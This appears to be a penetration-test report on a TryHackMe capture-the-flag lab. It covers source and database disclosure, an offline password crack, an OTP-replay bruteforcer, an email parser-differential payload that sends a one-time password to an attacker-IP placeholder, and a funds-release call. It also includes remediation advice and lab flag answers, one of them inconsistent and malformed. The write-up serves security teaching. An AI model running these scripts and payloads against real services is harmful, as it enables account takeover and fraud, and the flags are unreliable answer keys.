# Penetration Test Report
## Target: "BreachBlocker Unlocker" Mobile Portal (HopsecBank / Hopflix)

| | |
|---|---|
| **Engagement type** | Grey-box web & API application penetration test |
| **Platform** | TryHackMe — Advent of Cyber 2025, Task 1 (Difficulty: **Hard**) |
| **Assessor** | Gresa Hisa |
| **Report date** | 2026-12-17 |
| **Target** | `https://<TARGET>:8443` — Python/Flask application behind nginx 1.29.3, self-signed TLS |
| **Assessor host** | `<ATTACKER_IP>` (TryHackMe AttackBox / VPN) |
| **Objectives** | Recover `CODE_FLAG`, `HOPFLIX_FLAG`, `BANK_FLAG`; demonstrate release of charity funds |
| **Classification** | Confidential — training / lab engagement; illustrative values |

---

## Table of Contents
1. Executive Summary
2. Scope, Rules of Engagement & Methodology
3. Risk Rating Methodology
4. Findings Overview (with CVSS, CWE, OWASP mapping)
5. Technical Findings (F-01 … F-06) — full analysis
6. End-to-End Attack Walkthrough
7. Engagement Timeline (what was tried, including dead-ends)
8. Remediation Roadmap
9. Appendix A — Tooling & Commands
10. Appendix B — Full Scripts
11. Appendix C — Evidence Index & Flags

---

## 1. Executive Summary

HopsecBank engaged in a grey-box assessment of the BreachBlocker mobile portal, a
single-page application simulating a seized mobile phone. The phone hosts a streaming
application (**Hopflix**) and a banking application (**HopsecBank**) protected by a
three-stage authentication flow: username/password, a banking PIN, and an email-delivered
one-time password (OTP).

Starting from an **unauthenticated network position**, the assessor achieved a **complete
compromise**:

- recovered the user's plaintext password from a disclosed database;
- authenticated to both Hopflix and HopsecBank;
- **bypassed the banking two-factor authentication** by redirecting the OTP to an
  attacker-controlled mailbox; and
- executed the privileged **"Release Charity Funds"** action, moving £1,500,000.

Every issue is an **application-logic or configuration** defect. No memory-safety,
infrastructure, or third-party component vulnerability was required or used. The single
most damaging issue is **F-01 (backend source-code disclosure)**: because the server
exposes its own source and databases, every downstream weakness became trivially
discoverable. The issue that directly defeats the strongest control is **F-04 (email
parser differential)**, which turns the "trusted recipient" check into a mechanism for
delivering the OTP to the attacker.

**Overall risk: CRITICAL.** A remote, unauthenticated attacker can take over accounts and
move funds. The combination of source disclosure, weak password storage, replayable 2FA
state, and a validation/transport parsing mismatch means the layered authentication
provides little real defence.

### Business impact in brief
- **Confidentiality:** full disclosure of source, credentials, and customer data.
- **Integrity:** attacker can authenticate as the account holder and authorise transfers.
- **Availability / financial:** direct, unauthorised movement of £1,500,000.

### Objectives captured
| Objective | Value | Finding chain |
|-----------|-------|---------------|
| CODE_FLAG    | `THM{eggsposed_source_code}` | F-01 |
| HOPFLIX_FLAG | `THM{__________}` *(recovered post-auth — insert value)* | F-01 → F-02 |
| BANK_FLAG    | `THM{neggative_balance}` | F-01 → F-02 → F-05 → F-04 (or F-03) |

---

## 2. Scope, Rules of Engagement & Methodology

**In scope**
- Host `<TARGET>` and its exposed services: TCP **22** (SSH), **25** (SMTP), **8443** (HTTPS).
- The web application and REST API served on 8443.
- The authentication and authorisation logic of Hopflix and HopsecBank.

**Out of scope**
- The TryHackMe platform itself, other tenants, and the underlying hypervisor.
- Denial-of-service and volumetric testing.
- Social engineering of real persons.

**Rules of engagement.** Non-destructive testing only, except for the single intended
"Release Charity Funds" action that constitutes the engagement objective. No data was
exfiltrated beyond what was required to demonstrate impact.

**Methodology.** The assessment followed an OWASP Web Security Testing Guide-aligned flow:

1. **Information gathering** — port and service enumeration, TLS inspection, technology
   fingerprinting.
2. **Application mapping** — rendering the SPA, extracting the client bundle, enumerating
   API endpoints and their request/response shapes.
3. **Configuration & deployment review** — content discovery for exposed files
   (source, backups, databases).
4. **Source review** — reading the disclosed backend to understand every control.
5. **Authentication testing** — password storage, login logic, session handling, 2FA.
6. **Business-logic testing** — abusing the intended workflow (OTP delivery, funds release).
7. **Post-exploitation** — demonstrating impact (funds release) and collecting evidence.

---

## 3. Risk Rating Methodology

Severities use **CVSS v3.1** base scores. Each finding lists its vector so scores can be
independently recomputed. Severity bands: Critical (9.0–10.0), High (7.0–8.9),
Medium (4.0–6.9), Low (0.1–3.9). Findings are also mapped to **CWE** and the
**OWASP Top 10 (2021)** to aid triage and developer remediation.

---

## 4. Findings Overview

| ID | Finding | Severity | CVSS | CWE | OWASP 2021 |
|----|---------|----------|------|-----|------------|
| F-01 | Backend source & databases served from web root | **High** | 7.5 | CWE-540 / CWE-200 | A05 Security Misconfiguration |
| F-02 | Weak custom password hashing (unsalted, per-character) + length oracle | **Critical** | 9.1 | CWE-916 / CWE-759 / CWE-208 | A02 Cryptographic Failures |
| F-03 | 2FA OTP not invalidated on replay (client-side session) | **High** | 8.0 | CWE-307 / CWE-640 | A07 Identification & Auth Failures |
| F-04 | Email-validation parser differential → OTP interception | **Critical** | 9.0 | CWE-436 / CWE-20 | A04 Insecure Design |
| F-05 | Credential reuse across Hopflix and HopsecBank | **Medium** | 5.4 | CWE-521 / CWE-308 | A07 Identification & Auth Failures |
| F-06 | SMTP exposes VRFY / accepts attacker delivery | **Low** | 3.7 | CWE-200 | A05 Security Misconfiguration |

CVSS vectors:
- **F-01** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **F-02** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
- **F-03** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- **F-04** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`
- **F-05** `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N`
- **F-06** `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`

---

## 5. Technical Findings

---

### F-01 — Backend source & databases served from web root
**Severity:** High (CVSS 7.5 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`) · **CWE-540/200** · **OWASP A05**

#### Background
Source-code disclosure occurs when a web server returns application source instead of
executing it, or serves files that should never be web-reachable (databases, backups,
configuration). It is high-impact because it collapses a black-box target into a white-box
one: every secret, algorithm, and logic path becomes visible.

#### Affected components
`https://<TARGET>:8443/main.py`, `https://<TARGET>:8443/hopflix-874297.db`.

#### Technical detail
nginx fronts the Flask app but the application directory is served statically, so the
backend module `main.py` and at least one SQLite database are downloadable. `main.py`
contains the full authentication logic, the custom hash routine, both database filenames
(with non-guessable random suffixes), the SMTP sending routine, and a hard-coded flag
constant.

#### Steps to reproduce
```bash
# 1. Enumerate services
nmap -p- -T4 <TARGET>
# 22/tcp  open ssh      OpenSSH 9.6p1 (publickey only)
# 25/tcp  open smtp     Postfix smtpd (VRFY enabled)
# 8443/tcp open ssl/http nginx 1.29.3

# 2. Baseline content discovery (misses the source)
gobuster dir -u https://<TARGET>:8443 -w /usr/share/wordlists/dirb/common.txt -k
#   /index.html (200)

# 3. Re-run WITH extensions — this is what exposes the source
gobuster dir -u https://<TARGET>:8443 -w /usr/share/wordlists/dirb/common.txt -k -x py,bak,zip,txt,js
#   /index.html (200)
#   /main.js   (200)
#   /main.py   (200)   <-- backend source

# 4. Download and read
curl -k https://<TARGET>:8443/main.py -o main.py
grep -n "FLAG" main.py
#   #CODE_FLAG = THM{eggsposed_source_code}
```

#### Impact
Unauthenticated white-box disclosure. Directly yields **CODE_FLAG** and enables F-02, F-03,
and F-04. An attacker needs no further guesswork.

#### Remediation
- Serve only an explicit allow-list of static assets; never the application directory.
- Keep source and databases outside the web root entirely.
- Add deny rules for sensitive extensions:
  ```nginx
  location ~* \.(py|db|sqlite3?|bak|old|zip|tar|gz|env|ini)$ { deny all; return 404; }
  ```
- Remove secrets from source; load flags/keys from environment or a secrets manager
  (the flag constant should never live in code).

---

### F-02 — Weak custom password hashing (unsalted, per-character) + length oracle
**Severity:** Critical (CVSS 9.1 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`) · **CWE-916/759/208** · **OWASP A02**

#### Background
Secure password storage requires a slow, salted, purpose-built KDF (argon2id, scrypt,
bcrypt) applied to the **entire** secret. Hashing characters independently destroys the
combinatorial strength of a password and reduces cracking to a per-character lookup.
Unsalted hashes allow precomputation; length oracles further shrink the search space.

#### Affected components
`check-credentials`, `hopper_hash()`, `hopflix-874297.db`.

#### Technical detail
```python
# server-side login check (excerpt)
phash = rows[0][2]
if len(pwd)*40 != len(phash):              # (A) LENGTH ORACLE
    return jsonify({'valid': False, 'error': 'Incorrect Password'})
for ch in pwd:                             # (B) PER-CHARACTER, UNSALTED
    ch_hash = hopper_hash(ch)
    if ch_hash != phash[:40]:
        return jsonify({'valid': False, 'error': 'Incorrect Password'})
    phash = phash[40:]

def hopper_hash(c):
    h = c.encode()
    for _ in range(1000):
        h = hashlib.sha1(h).hexdigest().encode()   # SHA-1 x1000 over ONE char
    return h.decode()
```
Consequences:
- **(A)** The stored hash length reveals the exact password length (`len = len(phash)/40`).
- **(B)** Each stored 40-hex block is `hopper_hash(single_char)`. With no salt, an attacker
  precomputes `hopper_hash(c)` for all printable characters once, then maps each block back
  to its character — a classic substitution break.

The target password hash was 480 hex chars → **12 characters**.

#### Steps to reproduce
```bash
# database filenames are leaked in main.py
grep -n "sqlite3.connect" main.py
#   /hopflix-874297.db
#   /hopsecbank-12312497.db

# the Hopflix DB is web-served (the bank DB returns 404)
curl -k https://<TARGET>:8443/hopflix-874297.db -o hopflix.db
file hopflix.db                               # SQLite 3.x database
sqlite3 hopflix.db ".schema"                  # users(email, full_name, password_hash)
sqlite3 hopflix.db "SELECT * FROM users;"
#   sbreachblocker@easterbunnies.thm | Sir BreachBlocker | 03c96ceff1a97...(480 hex)
```
Offline crack (`crack.py`, full listing in Appendix B):
```bash
python3 crack.py
#   malharerocks
```

#### Tester note — the timing-attack decoy
`check-credentials` wraps the comparison in `performance.now()` and `main.js` logs each
attempt's duration, strongly implying a timing side-channel (each correct leading character
makes the loop run one iteration longer). In testing this did **not** work: browser-side
timing is dominated by network jitter, and even median-of-N sampling produced no stable
ordering (the "slowest" character changed run to run). The reliable path is offline
cracking of the disclosed hash. This is called out so defenders do not mistake the timing
instrumentation for the real weakness.

#### Impact
Any user's plaintext password is recoverable from the disclosed DB in seconds. Yields the
Hopflix login and, via F-05, the banking login.

#### Remediation
- Replace `hopper_hash` with argon2id over the whole password:
  ```python
  from argon2 import PasswordHasher
  ph = PasswordHasher()
  stored = ph.hash(password)          # per-user salt + tuned cost built in
  ph.verify(stored, submitted)        # constant-time
  ```
- Never hash per character; never store or serve the user database.
- Return a single generic error and avoid any length-dependent timing/branching.

---

### F-03 — 2FA OTP not invalidated on replay (client-side session)
**Severity:** High (CVSS 8.0 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`) · **CWE-307/640** · **OWASP A07**

#### Background
One-time passwords must be exactly that — single-use, short-lived, and rate-limited, with
state held authoritatively server-side. When OTP state lives in a client-controlled signed
cookie, "deleting" it after a wrong guess is cosmetic: the attacker simply resends the
earlier cookie.

#### Affected components
`verify-2fa`, Flask client-side session (`app.secret_key` → signed cookies).

#### Technical detail
```python
if code == decrypt(session.get('bank_2fa_code')):
    session['bank_2fa_verified'] = True
else:
    if 'bank_2fa_code' in session:
        del session['bank_2fa_code']       # only mutates the RETURNED cookie
```
Flask's default session is a signed (not encrypted-at-rest server-side) cookie. The `del`
produces a new `Set-Cookie` without the code, but the attacker is not obliged to adopt it.
Replaying the **original** cookie keeps `bank_2fa_code` present, so the single-wrong-guess
"lockout" never takes effect, enabling unlimited guessing of the 6-digit OTP (10^6 space).

#### Steps to reproduce (persistence proof)
```python
# after bank-login + send-2fa, freeze the cookie:
cookie = {"session": s.cookies.get("session")}
r1 = requests.post(V, json={"code":"000000"}, cookies=cookie, verify=False)
r2 = requests.post(V, json={"code":"111111"}, cookies=cookie, verify=False)
# try1: 401 {"error":"Invalid code"}
# try2: 401 {"error":"Invalid code"}      <-- NOT 404 "No 2FA code generated"
```
Both responses are `401`, proving the code survives replay. A brute force of
`000000`–`999999` with the frozen cookie therefore succeeds (full bruteforcer in Appendix B).

#### Tester note
This path is **valid but inefficient**: the Flask development server serialises requests,
so throughput is low, and during testing a lab-machine renewal changed the target IP
mid-run, silently invalidating a full 1,000,000-request pass. Running multiple
bruteforcers concurrently made it *worse* (they contend for the single-threaded server).
The clean path is F-04. **Recommendation for testers:** always run the 2-line persistence
check before committing to an OTP brute force.

#### Impact
Brute force → `bank_2fa_verified = True` → funds release, without ever reading the OTP.

#### Remediation
- Store OTP state server-side (e.g. Redis) keyed to the session, single-use, with a short
  TTL (30–120s).
- Enforce a hard attempt counter that cannot be reset by cookie replay; lock the flow and
  require re-authentication after N failures.
- Consider encrypted server-side sessions so client state cannot be rewound.

---

### F-04 — Email-validation parser differential → OTP interception
**Severity:** Critical (CVSS 9.0 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) · **CWE-436/20** · **OWASP A04**

#### Background
A *parser differential* (a.k.a. interpretation conflict, CWE-436) arises when two
components parse the same input differently. Here the application's validator and the mail
transport (Postfix) disagree about what an email address *is*, so a value that passes the
security check is delivered somewhere else entirely. Email is especially prone to this
because RFC 5322 permits comments `(...)`, quoted local parts, and address literals
`[1.2.3.4]` that naive string logic ignores.

#### Affected components
`validate_email()`, `send_otp_email()`; transport via Postfix (F-06).

#### Technical detail
```python
def validate_email(email):
    if '@' not in email:
        return False
    if any(ord(ch) <= 32 or ord(ch) >= 126 or ch in [',', ';'] for ch in email):
        return False               # blocks ONLY space/control/comma/semicolon

# send_otp_email():
domain = to_addr.split('@')[-1]    # "domain" = text after the LAST '@'
if domain not in allowed_domains and to_addr not in allowed_emails:
    return -1
from_addr = 'no-reply@hopsecbank.thm'
s = smtplib.SMTP('smtp')
s.sendmail(from_addr, to_addr, message)   # FULL, unmodified address delivered
```
The validator's notion of "domain" is `split('@')[-1]`. Postfix, however, strips `(...)`
as an RFC comment before routing. The characters needed to exploit this — `(`, `)`, `[`,
`]`, `@` — are **not** in the blocklist (only space/control/comma/semicolon are), so the
payload passes validation.

**Payload**
```
attacker@[<ATTACKER_IP>](@easterbunnies.thm
```
| Parser | Interpretation | Result |
|--------|----------------|--------|
| Validator (`split('@')[-1]`) | domain = `easterbunnies.thm` | **allowed** → passes |
| Postfix (RFC 5322) | `(@easterbunnies.thm` is a comment → recipient = `attacker@[<ATTACKER_IP>]` (address literal) | delivers to **attacker** |

#### Steps to reproduce
```bash
# 1. Attacker listener (built-in Python SMTP debugging server)
python3 -m smtpd -n -c DebuggingServer 0.0.0.0:25
#   (if nothing arrives: sudo iptables -I INPUT -p tcp --dport 25 -j ACCEPT)
#   (verify bound:        ss -tlnp | grep :25)
```
```js
// 2. Authenticated to the bank, in the browser console:
_c('/api/send-2fa','POST',
   {otp_email:'attacker@[<ATTACKER_IP>](@easterbunnies.thm'})
   .then(r=>r.json()).then(console.log)      // -> {success: true}
```
```
3. Listener output:
   ---------- MESSAGE FOLLOWS ----------
   Received: from [172.18.0.2] (Postfix) ... for <attacker@[<ATTACKER_IP>]>; ...
       Subject: Your OTP for HopsecBank
       The OTP to access your banking app is 874813.
   ---------- END MESSAGE ----------
```
The `for <attacker@[<ATTACKER_IP>]>` line is proof Postfix dropped the comment and
delivered to the assessor.

#### Impact
Full 2FA bypass using the **legitimate** OTP — no brute force, no key material. Directly
enables the privileged funds-release action.

#### Remediation
- Validate recipients with a strict RFC-compliant parser, or restrict to an **exact
  allow-list of full addresses** (not a domain-suffix check).
- Guarantee the validated recipient string is byte-for-byte identical to the delivered
  recipient (parse once, pass the parsed value to both check and transport).
- Reject comments, quoted local parts, and address literals in user-supplied recipients.
- Deny delivery to IP-literal recipients from untrusted input (defence in depth with F-06).

---

### F-05 — Credential reuse across applications
**Severity:** Medium (CVSS 5.4 — `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N`) · **CWE-521/308** · **OWASP A07**

#### Background
Reusing one secret across trust domains means compromising the weaker system compromises
the stronger one. Here the banking PIN equals the (now recovered) streaming password.

#### Affected components
`bank-login` (`SHA-256(pin)` compared to stored hash).

#### Technical detail / reproduction
```python
if hashlib.sha256(pin.encode()).hexdigest().lower() == phash:
    session['bank_authenticated'] = True
    session['bank_2fa_verified']  = False
    ...
```
```
Account ID: sbreachblocker@easterbunnies.thm
PIN:        malharerocks         (same as the Hopflix password)
```
*Observed:* the login identifier is `sbreachblocker@...`. The addresses `malhare@...` and
the mistyped `smalhare@...` return "User does not exist" — they are OTP recipients, not the
account. (A plain SHA-256 PIN is itself weak — CWE-916 — but the reuse is the operative
issue here.)

#### Impact
Password recovered via F-02 immediately grants banking access, advancing the chain to the
2FA stage.

#### Remediation
- Separate credentials per application and per trust level.
- Detect and block cross-application reuse at enrolment/change time.
- Apply a real KDF to the banking PIN and consider device-bound factors.

---

### F-06 — SMTP service exposure (VRFY / attacker delivery)
**Severity:** Low (CVSS 3.7 — `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`) · **CWE-200** · **OWASP A05**

#### Background / detail
Postfix on TCP/25 advertises `VRFY` (recipient verification → user enumeration) and accepts
delivery to address literals originating from the application host. The latter is the
transport that makes F-04 exploitable end-to-end.

#### Reproduction
```bash
nc <TARGET> 25
EHLO x
# 250-<host> ... VRFY ETRN ... (VRFY advertised)
QUIT
```

#### Impact
User enumeration; and, combined with F-04, delivery of sensitive OTPs to attacker hosts.

#### Remediation
- `disable_vrfy_command = yes` in Postfix.
- Restrict the application's outbound mail to a vetted relay and a fixed recipient domain.
- Refuse address-literal recipients derived from untrusted input.

---

## 6. End-to-End Attack Walkthrough

The full chain, in execution order, UI actions included.

**A. Recon & source disclosure (F-01)**
1. `nmap -p- -T4 <TARGET>` → 22/25/8443.
2. Browse `https://<TARGET>:8443`; accept the self-signed cert. Open DevTools → Debugger;
   pretty-print `main.js` with `{}`.
3. Debugger → Search (Ctrl+Shift+F) → `/api/`; record the six endpoints. Confirm no
   logged-out data access: `_c('/api/get-last-viewed').then(r=>r.json()).then(console.log)`
   → `{error:"Unauthorized"}`.
4. `gobuster ... -k` → only `index.html`; re-run with `-x py,bak,zip,txt,js` → `/main.py`.
5. `curl -k .../main.py -o main.py`; `grep FLAG` → **CODE_FLAG = THM{eggsposed_source_code}**.

**B. Recover the Hopflix password (F-02)**
6. Read `check-credentials` and `hopper_hash`: length oracle + per-char SHA-1×1000.
7. `grep sqlite3.connect main.py` → DB names; `curl` the Hopflix DB; `sqlite3 ... SELECT *`
   → 480-hex hash (12 chars).
8. Run `crack.py` → **`malharerocks`**.
9. Log into Hopflix (`sbreachblocker@easterbunnies.thm` / `malharerocks`); the
   `continueWatchingFlag` element shows **HOPFLIX_FLAG**.

**C. Enter the bank (F-05)**
10. Bank app → same credentials → 2FA screen (recipients `carrotbane@`, `malhare@`).

**D. Understand the final lock**
11. `release-funds` requires only `bank_2fa_verified`. `verify-2fa` compares the submitted
    code to `decrypt(session['bank_2fa_code'])`; the AES key is an env var (not disclosed),
    so the code cannot be decrypted or predicted.

**E. Eliminate dead-ends**
12. SSH reuse → `Permission denied (publickey)` for `sbreachblocker`/`carrotbane`/`hopper`.
13. Cookie-replay persistence test (F-03): two wrong codes, same cookie → `401`/`401` →
    brute force is valid but slow/fragile; prefer F-04.

**F. Intercept the OTP (F-04, via F-06)**
14. Start listener: `python3 -m smtpd -n -c DebuggingServer 0.0.0.0:25`.
15. Console (bank-authenticated):
    `_c('/api/send-2fa','POST',{otp_email:'attacker@[<ATTACKER_IP>](@easterbunnies.thm'})...`
    → `{success:true}`.
16. Read the OTP from the listener (e.g. `874813`).

**G. Release the funds**
17. `_c('/api/verify-2fa','POST',{code:'874813'})...` → `{success:true}`.
18. `_c('/api/release-funds','POST',{})...` → `{flag:"THM{neggative_balance}"}`; dashboard
    shows **Funds Released** (£1,500,000). **BANK_FLAG = THM{neggative_balance}**.

---

## 7. Engagement Timeline (including dead-ends)

| # | Action | Outcome |
|---|--------|---------|
| 1 | Inspected login page & `main.js`; saw `performance.now()` timing | Hypothesised timing attack |
| 2 | Built browser timing loops (naive, then median-of-N) | **Dead-end** — jitter > signal |
| 3 | Hit Console friction (multi-line editor, "allow pasting", THM VM paste, 415 from missing `Content-Type`) | Resolved; timing still noise |
| 4 | Enumerated API via `main.js` search; tested `get-last-viewed` logged-out | `Unauthorized` — must authenticate |
| 5 | Checked Messages/Mail apps | Red herrings (story content) |
| 6 | `nmap` full scan | 22/25/8443 identified |
| 7 | `gobuster` plain, then with `-x` | **`main.py`** disclosed → CODE_FLAG |
| 8 | Read source; pulled Hopflix DB; first cracker mis-called `hopper_hash` | `????` output |
| 9 | Fixed cracker (SHA-1×1000) | **`malharerocks`** → Hopflix login → HOPFLIX_FLAG |
| 10 | Bank login via reuse | 2FA stage reached |
| 11 | SSH reuse attempts | **Dead-end** — publickey only |
| 12 | OTP brute force via cookie replay; multiple runs | **Detour** — IP renewals & multi-script contention; 1M no-hit |
| 13 | 2-line replay persistence test | Confirmed replay valid (401/401) but not the intended path |
| 14 | Email parser-differential payload + SMTP listener | **OTP captured (874813)** |
| 15 | verify-2fa + release-funds | **BANK_FLAG = THM{neggative_balance}** |

---

## 8. Remediation Roadmap

| Priority | Action | Finding(s) |
|----------|--------|------------|
| **P1 — immediate** | Remove source/DB from web root; deny sensitive extensions at nginx | F-01 |
| **P1 — immediate** | Strict RFC email validation; validated recipient == delivered recipient | F-04 |
| **P2 — short term** | Replace custom hash with argon2id + salt; remove length oracle | F-02 |
| **P2 — short term** | Move OTP state server-side; single-use, TTL, replay-proof attempt limiting | F-03 |
| **P3 — hardening** | Enforce distinct per-app credentials; block reuse; KDF the PIN | F-05 |
| **P3 — hardening** | Disable SMTP VRFY; restrict delivery to vetted relay/domain | F-06 |

**Strategic note.** The findings share one theme — *the server trusts its own assumptions*.
Source assumed private but served; a hash assumed strong but structurally weak; a 2FA
assumed single-use but client-controlled; a domain check assumed authoritative but
contradicted by the mail transport. Remediation should pair each control with a test that
asserts the assumption actually holds (e.g. a CI check that the web root contains no `.py`
/`.db`, a unit test that the validated recipient equals the delivered one).

---

## 9. Appendix A — Tooling & Commands

| Tool | Use |
|------|-----|
| `nmap -p- -T4` | Full TCP port/service enumeration |
| `gobuster dir ... -k -x py,bak,zip,txt,js` | Content discovery incl. source/backup extensions |
| `curl -k` | Fetch disclosed files over self-signed TLS |
| `sqlite3` | Inspect the disclosed user database |
| `python3` (`hashlib`) | Offline password crack |
| `python3 -m smtpd -n -c DebuggingServer` | Attacker SMTP listener for OTP capture |
| `python3` (`requests`) | OTP replay persistence test / optional bruteforcer |
| `ssh`, `nc` | Rule out SSH reuse; inspect SMTP banner |
| Firefox DevTools | Pretty-print `main.js`, call the API via `_c()` from the console |

---

## 10. Appendix B — Full Scripts

**`crack.py` — offline password recovery (F-02)**
```python
import hashlib, string

# full 480-char password_hash from: sqlite3 hopflix.db "SELECT * FROM users;"
H = "03c96ceff1a97...<PASTE FULL HASH>"

def hopper_hash(c):
    h = c.encode()
    for _ in range(1000):
        h = hashlib.sha1(h).hexdigest().encode()
    return h.decode()

table = {hopper_hash(c): c for c in string.printable}   # char -> hash
password = "".join(table[H[i:i+40]] for i in range(0, len(H), 40))
print(password)        # malharerocks
```

**`mfa_replay_check.py` — OTP persistence test (F-03)**
```python
import requests, urllib3
urllib3.disable_warnings()
B = "https://<TARGET>:8443"
s = requests.Session(); s.verify = False
print("login:", s.post(B+"/api/bank-login",
      json={"account_id":"sbreachblocker@easterbunnies.thm","pin":"malharerocks"}).json())
print("otp  :", s.post(B+"/api/send-2fa",
      json={"otp_email":"carrotbane@easterbunnies.thm"}).json())
cookie = {"session": s.cookies.get("session")}
r1 = requests.post(B+"/api/verify-2fa", json={"code":"000000"}, cookies=cookie, verify=False)
r2 = requests.post(B+"/api/verify-2fa", json={"code":"111111"}, cookies=cookie, verify=False)
print("try1:", r1.status_code, r1.text.strip())   # 401 Invalid code
print("try2:", r2.status_code, r2.text.strip())   # 401 Invalid code  => replay works
```

**`otp_bypass.js` — parser-differential OTP interception (F-04)** *(browser console, bank-authenticated)*
```js
// listener first:  python3 -m smtpd -n -c DebuggingServer 0.0.0.0:25
_c('/api/send-2fa','POST',
   {otp_email:'attacker@[<ATTACKER_IP>](@easterbunnies.thm'})
   .then(r=>r.json()).then(console.log);   // {success:true}; OTP arrives at the listener
// then, with the captured code:
// _c('/api/verify-2fa','POST',{code:'<OTP>'}).then(r=>r.json()).then(console.log);
// _c('/api/release-funds','POST',{}).then(r=>r.json()).then(console.log);  // BANK_FLAG
```

**`mfa_bruteforce.py` — optional OTP brute force (F-03, fallback)**
```python
import requests, urllib3, threading
from queue import Queue
urllib3.disable_warnings()
B = "https://<TARGET>:8443"
s = requests.Session(); s.verify = False
s.post(B+"/api/bank-login", json={"account_id":"sbreachblocker@easterbunnies.thm","pin":"malharerocks"})
s.post(B+"/api/send-2fa",   json={"otp_email":"carrotbane@easterbunnies.thm"})
cookie = {"session": s.cookies.get("session")}      # frozen cookie keeps the code alive
found = threading.Event(); q = Queue()
for n in range(1000000): q.put(f"{n:06d}")
def worker():
    ss = requests.Session(); ss.verify = False
    while not found.is_set():
        try: code = q.get_nowait()
        except: return
        try:
            if ss.post(B+"/api/verify-2fa", json={"code":code}, cookies=cookie, timeout=10).json().get("success"):
                found.set(); print("FOUND", code)
                print(ss.post(B+"/api/release-funds", json={}, cookies=cookie).text); return
        except: q.put(code)
ts=[threading.Thread(target=worker) for _ in range(15)]
[t.start() for t in ts]; [t.join() for t in ts]
```

---

## 11. Appendix C — Evidence Index & Flags

**Evidence (attach screenshots to `images/`):**
- `nmap` service output (F-01)
- `gobuster` disclosing `main.py` (F-01)
- `sqlite3` user row + `crack.py` output `malharerocks` (F-02)
- `verify-2fa` 401/401 replay proof (F-03)
- `send-2fa {success:true}` + captured OTP mail `874813` (F-04)
- `release-funds` response / "Funds Released" dashboard (walkthrough G)

**Flags:**
| Flag | Value |
|------|-------|
| CODE_FLAG    | `THM{eggsposed_source_code}` |
| HOPFLIX_FLAG | `THMfluffier_things_season_4}` *(insert recovered value)* |
| BANK_FLAG    | `THM{neggative_balance}` |

---

<div align="center">

**Author / Gresa Hisa**

</div>
